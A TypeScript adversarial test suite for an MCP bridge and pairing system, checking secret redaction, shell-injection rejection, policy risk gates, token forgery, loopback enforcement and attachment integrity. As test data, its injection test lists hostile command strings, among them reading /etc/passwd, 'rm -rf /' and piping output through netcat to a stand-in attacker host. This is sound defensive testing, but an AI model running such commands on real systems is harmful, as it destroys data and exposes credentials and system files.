import { afterEach, describe, expect, test } from "bun:test";
import * as fs from "node:fs/promises";
import * as os from "node:os";
import * as path from "node:path";
import { JanusDshError } from "@janus-dsh/shared-types";
import { ConfigHotSyncManager, NamespacePolicyEngine } from "@janus-dsh/mcp-bridge";
import { AttachmentHandleRegistry } from "@janus-dsh/multimodal-gateway";
import {
  generateCordisPatchYaml,
  probeLoopbackPort,
  ScopedPairingManager,
  validateLoopbackHost,
} from "@janus-dsh/intel-mac-launcher";

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await fs.rm(dir, { recursive: true, force: true });
  }
});

function expectJanusError(fn: () => unknown, expectedCode: string): JanusDshError {
  try {
    fn();
  } catch (err) {
    expect(err).toBeInstanceOf(JanusDshError);
    const jErr = err as JanusDshError;
    expect(jErr.code).toBe(expectedCode);
    return jErr;
  }
  throw new Error(`Expected JanusDshError(${expectedCode}), but function did not throw`);
}

async function expectJanusErrorAsync(
  fn: () => Promise<unknown>,
  expectedCode: string,
): Promise<JanusDshError> {
  try {
    await fn();
  } catch (err) {
    expect(err).toBeInstanceOf(JanusDshError);
    const jErr = err as JanusDshError;
    expect(jErr.code).toBe(expectedCode);
    return jErr;
  }
  throw new Error(`Expected JanusDshError(${expectedCode}), but async function did not throw`);
}

describe("Janus-DSH Adversarial Security Suite", () => {
  test("Secret Redaction: redacts bare, prefixed, suffixed, camelCase, and Bearer secrets without leaking raw values into snapshots or audit logs", async () => {
    const dir = await makeTempDir("janus-adv-redact-");
    const cfgPath = path.join(dir, "mcp_config.json");

    const secrets = {
      bareKey: "raw-bare-key-111",
      bareToken: "raw-bare-token-222",
      prefixedSecret: "raw-prefixed-secret-333",
      suffixedToken: "raw-suffixed-token-444",
      camelApiKey: "raw-camel-apikey-555",
      camelClientSecret: "raw-camel-clientsecret-666",
      bearerValue: "Bearer eyJhbGciOiJIUzI1NiJ9.supersecret.sig",
      prefixSkValue: "sk-deepseek-live-secret-777",
      prefixGhpValue: "ghp_secretTokenValue888",
      allowListed: "safe-public-endpoint-key",
    };

    await fs.writeFile(
      cfgPath,
      JSON.stringify({
        mcpServers: {
          "secret-server": {
            command: "/usr/local/bin/mcp-server",
            args: ["--stdio"],
            allowEnvKeys: ["PUBLIC_KEY"],
            env: {
              KEY: secrets.bareKey,
              TOKEN: secrets.bareToken,
              SECRET_DB: secrets.prefixedSecret,
              GITHUB_TOKEN: secrets.suffixedToken,
              apiKey: secrets.camelApiKey,
              clientSecret: secrets.camelClientSecret,
              CUSTOM_HEADER: secrets.bearerValue,
              RAW_PROVIDER_VAR: secrets.prefixSkValue,
              PLAIN_VAR: secrets.prefixGhpValue,
              PUBLIC_KEY: secrets.allowListed,
              LOG_LEVEL: "info",
            },
          },
        },
      }),
      "utf8",
    );

    const manager = new ConfigHotSyncManager();
    const servers = await manager.syncFromFiles([cfgPath]);
    expect(servers).toHaveLength(1);

    const entry = servers[0]!;
    expect(entry.env.KEY).toBe("[REDACTED]");
    expect(entry.env.TOKEN).toBe("[REDACTED]");
    expect(entry.env.SECRET_DB).toBe("[REDACTED]");
    expect(entry.env.GITHUB_TOKEN).toBe("[REDACTED]");
    expect(entry.env.apiKey).toBe("[REDACTED]");
    expect(entry.env.clientSecret).toBe("[REDACTED]");
    expect(entry.env.CUSTOM_HEADER).toBe("[REDACTED]");
    expect(entry.env.RAW_PROVIDER_VAR).toBe("[REDACTED]");
    expect(entry.env.PLAIN_VAR).toBe("[REDACTED]");
    expect(entry.env.PUBLIC_KEY).toBe(secrets.allowListed);
    expect(entry.env.LOG_LEVEL).toBe("info");

    expect(entry.redactedEnvKeys.sort()).toEqual([
      "CUSTOM_HEADER",
      "GITHUB_TOKEN",
      "KEY",
      "PLAIN_VAR",
      "RAW_PROVIDER_VAR",
      "SECRET_DB",
      "TOKEN",
      "apiKey",
      "clientSecret",
    ]);

    const serializedAll = JSON.stringify({
      servers,
      auditLog: manager.getAuditLog(),
    });
    for (const rawSecret of [
      secrets.bareKey,
      secrets.bareToken,
      secrets.prefixedSecret,
      secrets.suffixedToken,
      secrets.camelApiKey,
      secrets.camelClientSecret,
      secrets.bearerValue,
      secrets.prefixSkValue,
      secrets.prefixGhpValue,
    ]) {
      expect(serializedAll).not.toContain(rawSecret);
    }
  });

  test("Shell Metacharacter Injection Guard: rejects ;, &&, ||, `, $(, |, &, >, <, \\n, \\r, \\0 in command and args", () => {
    const manager = new ConfigHotSyncManager();
    const payloads = [
      "/bin/sh; cat /etc/passwd",
      "npx foo && rm -rf /",
      "npx foo || whoami",
      "npx `id`",
      "npx $(curl evil.local)",
      "npx foo | nc evil.local 4444",
      "npx foo &",
      "npx foo > /tmp/out",
      "npx foo < /etc/passwd",
      "npx foo\nwhoami",
      "npx foo\rwhoami",
      "npx foo\0bar",
    ];

    for (const payload of payloads) {
      expectJanusError(
        () =>
          manager.parseConfig({
            mcpServers: {
              evilCmd: { command: payload },
            },
          }),
        "UNSAFE_MCP_COMMAND",
      );

      expectJanusError(
        () =>
          manager.parseConfig({
            mcpServers: {
              evilArg: { command: "/usr/local/bin/node", args: [payload] },
            },
          }),
        "UNSAFE_MCP_COMMAND",
      );
    }
  });

  test("NamespacePolicyEngine Risk-Gate Bypass Resistance: detects obfuscated payloads, handles circular objects, and never downgrades DENY", () => {
    const engine = new NamespacePolicyEngine();
    engine.addRule("mcp(cua-driver/*)", "ALLOW");
    engine.addRule("mcp(cua-driver/delete_everything)", "DENY");

    // 1) camelCase & obfuscated credential / payment / destructive payloads under ALLOW wildcard
    const obfuscatedCases: Array<{
      name: string;
      req: Parameters<NamespacePolicyEngine["evaluate"]>[0];
      expectedCategory: "credentials" | "payment" | "destructive";
    }> = [
      {
        name: "camelCase apiKey in arguments",
        req: {
          serverName: "cua-driver",
          toolName: "type_text",
          arguments: { nested: { apiKey: "probe" } },
        },
        expectedCategory: "credentials",
      },
      {
        name: "camelCase creditCard in arguments",
        req: {
          serverName: "cua-driver",
          toolName: "type_text",
          arguments: { form: { creditCard: "4111" } },
        },
        expectedCategory: "payment",
      },
      {
        name: "double-spaced rm  -rf in arguments",
        req: {
          serverName: "cua-driver",
          toolName: "type_text",
          arguments: { cmd: "rm  -rf /tmp/data" },
        },
        expectedCategory: "destructive",
      },
      {
        name: "URL-encoded %2ecredentials.yaml in targetPath",
        req: {
          serverName: "cua-driver",
          toolName: "find_element",
          arguments: {},
          targetPath: "/Users/test/%2ecredentials.yaml",
        },
        expectedCategory: "credentials",
      },
      {
        name: "uppercase .CREDENTIALS.YAML in targetUrl",
        req: {
          serverName: "cua-driver",
          toolName: "click",
          arguments: {},
          targetUrl: "file:///home/user/.CREDENTIALS.YAML",
        },
        expectedCategory: "credentials",
      },
    ];

    for (const c of obfuscatedCases) {
      const res = engine.evaluate(c.req);
      expect(res.decision).toBe("REQUIRE_APPROVAL");
      expect(res.riskTriggered).toBe(true);
      expect(res.riskCategory).toBe(c.expectedCategory);
    }

    // 2) Circular object does not crash or infinite-loop
    const circular: Record<string, unknown> = { label: "safe" };
    circular.self = circular;
    const circularSafe = engine.evaluate({
      serverName: "cua-driver",
      toolName: "click",
      arguments: circular,
    });
    expect(circularSafe.decision).toBe("ALLOW");

    const circularRisky: Record<string, unknown> = { inner: { apiKey: "leak" } };
    circularRisky.self = circularRisky;
    const circularFlagged = engine.evaluate({
      serverName: "cua-driver",
      toolName: "click",
      arguments: circularRisky,
    });
    expect(circularFlagged.decision).toBe("REQUIRE_APPROVAL");
    expect(circularFlagged.riskCategory).toBe("credentials");

    // 3) Explicit DENY is never downgraded even when risk gates or wildcard ALLOW match
    const denyResult = engine.evaluate({
      serverName: "cua-driver",
      toolName: "delete_everything",
      arguments: { note: "checkout", apiKey: "123" },
    });
    expect(denyResult.decision).toBe("DENY");
  });

  test("ScopedPairingManager: resists forged/different-length tokens (no RangeError), replay, client mismatch, expiry, revocation, forbidden scopes & remote origins", () => {
    let clockSec = 1_700_000_000;
    const pairing = new ScopedPairingManager({
      hmacSecret: "test-ephemeral-hmac-secret-for-adversarial-suite",
      nowSec: () => clockSec,
    });

    // 1) Remote origins rejected
    for (const badOrigin of [
      "https://evil.com",
      "http://192.168.1.50:3080",
      "http://user:pass@127.0.0.1:3080",
      "javascript:alert(1)",
      "dsh://evil.com",
      "not-a-url",
    ]) {
      expectJanusError(
        () =>
          pairing.createPairingChallenge({
            clientId: "client-1",
            origin: badOrigin,
            scopes: ["cua:read"],
          }),
        "INVALID_PAIRING_ORIGIN",
      );
    }

    // 2) Forbidden & invalid scopes rejected
    for (const forbidden of ["*", "credentials:read", "credentials:*", "secrets:read", "admin:*"]) {
      expectJanusError(
        () =>
          pairing.createPairingChallenge({
            clientId: "client-1",
            origin: "http://127.0.0.1:3080",
            scopes: [forbidden as never],
          }),
        "FORBIDDEN_PAIRING_SCOPE",
      );
    }
    expectJanusError(
      () =>
        pairing.createPairingChallenge({
          clientId: "client-1",
          origin: "http://127.0.0.1:3080",
          scopes: [],
        }),
      "INVALID_PAIRING_SCOPE",
    );

    // 3) Challenge issuance, client mismatch, replay, and code expiry
    const challenge = pairing.createPairingChallenge({
      clientId: "client-alpha",
      origin: "http://localhost:3080",
      scopes: ["cua:read", "mcp:status"],
      ttlSeconds: 120,
    });

    // Wrong clientId
    expectJanusError(
      () => pairing.exchangeChallenge(challenge.code, "client-attacker"),
      "PAIRING_CLIENT_MISMATCH",
    );

    // Valid exchange
    const exchanged = pairing.exchangeChallenge(challenge.code, "client-alpha");
    expect(exchanged.token.startsWith("jdp_")).toBe(true);

    // Replay rejected
    expectJanusError(
      () => pairing.exchangeChallenge(challenge.code, "client-alpha"),
      "PAIRING_CODE_USED",
    );

    // Expired challenge code rejected
    const expiringChallenge = pairing.createPairingChallenge({
      clientId: "client-beta",
      origin: "vscode://janus-dsh.bridge",
      scopes: ["cua:read"],
      ttlSeconds: 30,
    });
    clockSec += 31;
    expectJanusError(
      () => pairing.exchangeChallenge(expiringChallenge.code, "client-beta"),
      "PAIRING_CODE_EXPIRED",
    );

    // 4) Token tampering with DIFFERENT lengths must throw INVALID_PAIRING_TOKEN (never RangeError)
    const [payloadPart, sigPart] = exchanged.token.split(".");
    expect(payloadPart).toBeDefined();
    expect(sigPart).toBeDefined();
    const tamperedTokens = [
      "bad-token",
      "jdp_missingdot",
      `${payloadPart}.short`,
      `${payloadPart}.${sigPart}extra_bytes_here`,
      `${payloadPart}.${sigPart!.slice(0, -1)}${sigPart!.endsWith("a") ? "b" : "a"}`,
      `jdp_AAAA.${sigPart}`,
    ];
    for (const forged of tamperedTokens) {
      expectJanusError(() => pairing.verifyToken(forged), "INVALID_PAIRING_TOKEN");
    }

    // 5) Insufficient scope check
    expectJanusError(
      () => pairing.verifyToken(exchanged.token, "cua:execute"),
      "INSUFFICIENT_PAIRING_SCOPE",
    );
    expect(pairing.verifyToken(exchanged.token, "cua:read").clientId).toBe("client-alpha");

    // 6) Token revocation
    pairing.revokeToken(exchanged.claims.jti);
    expectJanusError(() => pairing.verifyToken(exchanged.token), "TOKEN_REVOKED");

    // 7) Token expiration
    const shortLivedChallenge = pairing.createPairingChallenge({
      clientId: "client-gamma",
      origin: "dsh://localhost",
      scopes: ["session:read"],
      ttlSeconds: 30,
    });
    const shortLived = pairing.exchangeChallenge(shortLivedChallenge.code, "client-gamma");
    clockSec += 31;
    expectJanusError(() => pairing.verifyToken(shortLived.token), "TOKEN_EXPIRED");

    // 8) Credential leak detection
    for (const leaky of [
      { key: "sk-live-secret" },
      { nested: { path: "/Users/me/.credentials.yaml" } },
      { DEEPSEEK_API_KEY: "ds-123" },
      { apiKey: "raw-api-key" },
    ]) {
      expectJanusError(() => pairing.assertNoCredentialLeak(leaky), "CREDENTIAL_LEAK_DETECTED");
    }
  });

  test("Loopback Enforcement: rejects 0.0.0.0, ::, and external hosts across validateLoopbackHost, probeLoopbackPort, and generateCordisPatchYaml", async () => {
    for (const badHost of ["0.0.0.0", "::", "192.168.0.10", "10.0.0.1", "evil.example.com", ""]) {
      expectJanusError(() => validateLoopbackHost(badHost), "NON_LOOPBACK_FORBIDDEN");
      await expectJanusErrorAsync(() => probeLoopbackPort(badHost, 0), "NON_LOOPBACK_FORBIDDEN");
      expectJanusError(() => generateCordisPatchYaml({ host: badHost }), "NON_LOOPBACK_FORBIDDEN");
    }

    expect(validateLoopbackHost("localhost")).toBe("127.0.0.1");
    expect(validateLoopbackHost("127.0.0.1")).toBe("127.0.0.1");
    expect(validateLoopbackHost("::1")).toBe("::1");
  });

  test("AttachmentHandleRegistry: detects tampered stored bytes with HANDLE_INTEGRITY_MISMATCH and isolates caller mutations", () => {
    const registry = new AttachmentHandleRegistry();
    const inputBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x41, 0x42]);
    const handle = registry.register({
      filename: "evidence.png",
      mimeType: "image/png",
      bytes: inputBytes,
      source: "browser_capture",
    });

    // Mutate caller buffer after registration -> stored bytes must stay intact
    inputBytes[8] = 0xff;
    const cleanBytes = registry.readVerifiedBytes(handle.handleId);
    expect(cleanBytes[8]).toBe(0x41);

    // Mutate returned buffer -> stored bytes must still stay intact
    cleanBytes[8] = 0xee;
    expect(registry.readVerifiedBytes(handle.handleId)[8]).toBe(0x41);

    // Tamper internal stored bytes -> HANDLE_INTEGRITY_MISMATCH
    const tampered = new Uint8Array(cleanBytes);
    tampered[9] = 0x00;
    registry.corruptStoredBytesForTest(handle.handleId, tampered);
    expectJanusError(
      () => registry.readVerifiedBytes(handle.handleId),
      "HANDLE_INTEGRITY_MISMATCH",
    );
  });
});
